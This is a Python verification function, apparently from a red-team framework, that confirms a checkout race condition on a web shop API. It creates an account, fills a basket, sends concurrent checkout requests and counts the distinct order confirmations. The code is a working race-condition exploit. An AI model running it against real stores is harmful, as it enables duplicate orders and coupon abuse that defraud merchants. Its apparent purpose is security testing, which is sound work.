import secrets
import concurrent.futures

from redteam.transport.client import TransportClient


def verify_checkout_race_condition(base_url: str, run_id: str = "RUN-2026-001", concurrency: int = 5) -> dict:
    """
    Confirms a race condition only when MULTIPLE concurrent checkout
    requests against the SAME basket each succeed with a DISTINCT order
    confirmation — proving the basket is not atomically locked/cleared
    after the first successful checkout, which could be abused to apply a
    single-use discount or coupon more than once. Never confirmed on a
    single success; requires more than one distinct order_id from the
    same basket.
    """
    client = TransportClient(run_id)
    suffix = secrets.token_hex(4)
    email = f"race_{suffix}@example.com"
    password = "Password12345"

    client.request(
        "POST", f"{base_url}/api/Users",
        json={"email": email, "password": password, "role": "customer"},
    )
    login = client.request(
        "POST", f"{base_url}/rest/user/login",
        json={"email": email, "password": password},
    )
    data = login.json()["authentication"]
    token, bid = data["token"], data["bid"]

    client.request(
        "POST", f"{base_url}/api/BasketItems/",
        json={"BasketId": bid, "ProductId": 1, "quantity": 1},
        headers={"Authorization": f"Bearer {token}"},
    )

    def do_checkout():
        resp = client.request(
            "POST", f"{base_url}/rest/basket/{bid}/checkout",
            headers={"Authorization": f"Bearer {token}"},
        )
        return resp.status_code, resp.text

    with concurrent.futures.ThreadPoolExecutor(max_workers=concurrency) as executor:
        futures = [executor.submit(do_checkout) for _ in range(concurrency)]
        results = [f.result() for f in futures]

    successful_orders = set()
    for status, body in results:
        if status == 200 and "orderConfirmation" in body:
            import json
            successful_orders.add(json.loads(body)["orderConfirmation"])

    confirmed = len(successful_orders) > 1

    client.close()
    return {
        "confirmed": confirmed,
        "basket_id": bid,
        "concurrent_requests": concurrency,
        "distinct_successful_orders": len(successful_orders),
        "order_ids": list(successful_orders),
    }
